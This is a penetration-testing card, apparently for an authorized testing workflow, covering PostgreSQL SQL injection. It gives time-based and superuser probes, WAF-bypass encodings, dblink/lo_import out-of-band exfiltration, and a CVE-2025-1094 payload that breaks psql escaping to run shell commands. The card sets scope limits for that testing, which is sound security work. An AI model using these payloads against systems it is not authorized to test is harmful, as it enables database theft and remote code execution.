# PostgreSQL Injection: dblink/COPY Network Abuse, WAF Bypass, and psql Escaping Break (CVE-2025-1094)

`pentesting-web/sql-injection/postgresql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/README.md)

> PostgreSQL SQLi exploitation toolkit: dblink/lo_import OOB exfiltration and network interaction, XML/hex/CHR/dollar-quote WAF-bypass building blocks, stacked time-based side effects, and an invalid-multibyte-lead-byte trick that breaks libpq escaping feeding psql scripts to reach \! shell command execution.

## Fire when you see (fingerprints)
- PostgreSQL backend confirmed via SQLi (error strings, pg_sleep timing)
- dblink extension available (dblink_connect, lo_import)
- backend that escapes input with PQescapeString/PQescapeStringConn/PQescapeLiteral/PQescapeIdentifier then pipes a SQL script to the psql client (appliances/admin tools)
- error 'invalid byte sequence for encoding "UTF8": 0xc0 0x27'
- client_encoding BIG5 with server encoding EUC_TW or MULE_INTERNAL


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a SQLi-reachable param · *do:* confirm injection AND PostgreSQL specifically — `;select pg_sleep(5)-- -` on the candidate sink, or fingerprint a PG-format error · *expect:* ~5s delay only on the pg_sleep variant, or a PostgreSQL error signature · *→* pass: P1 · fail: not PG (e.g. the primary app is PHP/likely MySQL, and any Postgres-backed surface — such as a self-hosted Metabase/BI connector host — was observed 521/down) → class not present, stop.
- [P0.2] controlled accounts; proxy on; stand up an **attacker-owned PostgreSQL listener + Collaborator** for OOB. Baseline the candidate (form-encoded verb, `<csrf-token>` from preceding GET; `$.param` never omits keys). **Floor:** OOB only to your own endpoints.

**P1 · Surface mapping**
- [P1.1] Verb-dispatcher params reaching SQL (product/order search/filter/sort/id verbs) — promote only once P0 confirms PG.
- [P1.2] BI/analytics connectors genuinely Postgres/Redshift-backed (Metabase-style) — the only realistic PG surface here; re-check liveness (was 521/down).
- [P1.3] Stacked-query capability: does the sink's client API allow `;`-stacked statements (needed for `pg_sleep` side-effect, `dblink`, and the `\!` chain)? Even without a clean second result, the `pg_sleep` side-effect may still be observable.

**P2 · Detection probes**
- [P2.1] *do:* stacked time test `id=1; select pg_sleep(10);-- -` · *expect:* ~10s delay · *→* pass: P3. **Floor:** single shot, low volume.
- [P2.2] *do:* superuser oracle (see Payloads) · *expect:* 10s delay iff `is_superuser='on'` · *→* gates the P4.2/P5 dblink/COPY/lo_import rungs.
- [P2.3] *do:* psql-escaping break — compare a normal value, a raw `0xC0` byte, then `0xC0`+`'` (CVE-2025-1094; only where an appliance/admin tool pipes libpq-escaped input to the `psql` client) · *expect:* error/behaviour change ONLY on the last — `invalid byte sequence for encoding "UTF8": 0xc0 0x27` · *→* pass: P4.3.

**P3 · Confirmation**
- [P3.1] *do:* baseline value vs single `pg_sleep` injected, repeated to rule out jitter · *expect:* delay delta reproducible only with the payload · *→* pass: P4.
- [P3.2] *do:* if filtered, re-send the same oracle via WAF-bypass building blocks — `CHR()` concat, dollar-quote `$$…$$`, or hex `convert_from('\x…','UTF8')` (see Bypasses/Payloads) · *expect:* oracle fires through the filter · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read via `query_to_xml('select * from pg_user',true,true,'')` or any `LIMIT 1` source · *expect:* one XML value/row returned · *→* pass: P4.2. **Floor:** never `database_to_xml` on prod (whole-DB → DoS + mass third-party PII); `LIMIT 1`, one record, stop.
- [P4.2] *do:* OOB exfil — `lo_import` a benign server file to a large object, embed the OID in a `dblink_connect` connstring to YOUR PG endpoint · *expect:* one benign value (e.g. version string) lands at your listener · *→* pass: P4.3. **Floor:** own endpoint only, one record, stop.
- [P4.3] *do:* RCE via CVE-2025-1094 `psql \!` (confirmed psql-fed appliance only) — `hax\xC0'; \! id #` · *expect:* `id` output or OOB marker · *→* pass: P5. **Floor:** benign cmd (`id`/OOB ping) only, operator-fires, one proof, nothing destructive.

**P5 · Escalation & chaining**
- [P5.1] `dblink`/`COPY FROM` → internal port-scan + NTLM challenge-response capture (Related: network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure). **Floor: REFERENCE-ONLY on prod** — internal scanning/NTLM capture needs explicit operator approval; name as ceiling, do not fire.
- [P5.2] superuser → `COPY … FROM PROGRAM`/full RCE, and `database_to_xml` full dump — ceiling only, **not fired** (DoS/mass-PII floor).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + modified + the single changed variable, raw req/resp, OOB listener log, and video PoC of the delay/`\!` proof. Run the 8-gate; severity = demonstrated ceiling (time-based confirm < OOB read < `\!` RCE), never imagined.

**P7 · Write-back**
- record confirmed / refuted (e.g. "backend not PostgreSQL") / blocked-by-control + evidence ref to this card's results and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays the injection and observes a **reproducible timing delta** on a bounded `pg_sleep` predicate (injected vs baseline, repeated to rule out jitter) — never by pulling real rows; escalation rungs confirm by a **unique-token OOB callback** at the operator PG listener/collaborator (dblink/lo_import exfil) or, for the CVE-2025-1094 `\!` rung, **benign per-OS command output**. The payload variant fires the signal; the literal baseline does not.
- **Success shapes:** Postgres sleep primitive `pg_sleep(N)` + error fingerprint `PG::SyntaxError` / `ERROR:  syntax error at or near` / `invalid input syntax`; superuser oracle delay iff `is_superuser='on'`; WAF-bypass re-fires of the SAME oracle (`CHR()` concat · `$$…$$`/`$TAG$` dollar-quote · `convert_from('\x…','UTF8')` hex) still delay; dblink/lo_import OOB hit at your PG endpoint (large-object content in the `dblink_connect` username field); psql-escaping break = error only on `0xC0`+`'` (`invalid byte sequence for encoding "UTF8": 0xc0 0x27`) then `\! id` → Linux `uid=`/`gid=` (Windows `NT AUTHORITY`). A stacked statement returning no clean second result but still delaying is a pass, not a negative.
- **Benign proof (floor):** one bounded `pg_sleep` (single shot, low volume, no loop), or a `LIMIT 1` / `query_to_xml('…',true,true,'')` one-record read — never `database_to_xml` (whole-DB DoS + mass PII); OOB to your own endpoint only; the `\!` rung operator-fires one read-only command. No data exfiltration, no writes, no internal port-scan / NTLM capture on prod.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: timing/boolean-confirmed with no data path = High-at-most; planted-sentinel / `query_to_xml` adjacent-table read = High; `dblink`/`COPY FROM PROGRAM` or CVE-2025-1094 `\!` command exec = Critical.
- **Fallback:** clean deterministic oracle (timing delta + OOB callback + per-OS command marker).

**Dedup:** per-input · key = each injection sink reaching the PG parser (host + route-template + the param) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Stacked time test: id=1; select pg_sleep(10);-- -
- Superuser oracle: 1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -
- Confirm psql-escaping break by comparing a normal value, a value with a raw 0xC0 byte, and 0xC0 followed by a single quote; error or behaviour change only in the last case indicates broken escaping


## Exploitation
- lo_import loads a server-side file as a large object (OID); embed the OID in a dblink_connect connection string to an attacker PostgreSQL endpoint for OOB exfiltration of large-object contents in the username
- dblink + COPY FROM for privilege escalation, port scanning, NTLM challenge-response capture, and exfiltration
- query_to_xml / database_to_xml collapse many rows / whole DB into one XML value/row
- psql break: a lead byte like 0xC0 claims 2 bytes so a following ' (0x27) is copied un-doubled; psql rejects the invalid sequence, the raw ' closes the literal, and \! meta-command runs an OS shell command


## Escalation
- dblink network interaction => privilege escalation / internal port scan / NTLM capture
- CVE-2025-1094 (and CVE-2024-12356 BeyondTrust) => OS command execution via psql \! meta-command
- database_to_xml => full database dump in a single row


## Bypasses
- String functions as WAF-bypass building blocks
- Hex via convert_from('\x...','UTF8') to pass whole queries as hex and bypass filters
- CHR(65)||CHR(87)... character concatenation when quotes are forbidden (basic SELECT/INSERT/DELETE only)
- Dollar-quoting: $$hacktricks$$ or $TAG$hacktricks$TAG$ instead of single quotes
- Invalid UTF-8 multibyte lead byte (0xC0/0xE0 + quote) defeats libpq escaping fed to psql


## Payloads
```
id=1; select pg_sleep(10);-- -
SELECT query_to_xml('select * from pg_user',true,true,'')
SELECT database_to_xml(true,true,'')
SELECT CHR(65)||CHR(87)||CHR(65)||CHR(69)
SELECT $$hacktricks$$;  SELECT $TAG$hacktricks$TAG$;
;select query_to_xml(convert_from('\x73656c...','UTF8'),true,true,'')-- -h
hax\xC0'; \! id #
```


## Tools
- sqlmap
- PayloadsAllTheThings PostgreSQL Injection cheatsheet
- psql meta-commands (\!)


## Notes
- Whether a sink accepts stacked queries depends on its client library/execution API; even without a second clean result, pg_sleep side effect may still be observable
- query_to_xml/database_to_xml can DoS the server or your own client on large data
- CHR concatenation does not work for all SQL statements
- CVE-2025-1094 fixed in PostgreSQL 17.3, 16.7, 15.11, 14.16, 13.19
- Same bug class as the GBK quote bypass but in the client tool parsing escaped output


## Related
- network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md
- network-services-pentesting/pentesting-postgresql.md
- pentesting-web/sql-injection/README.md#gbk-authentication-bypass
- CVE-2025-1094
- CVE-2024-12356
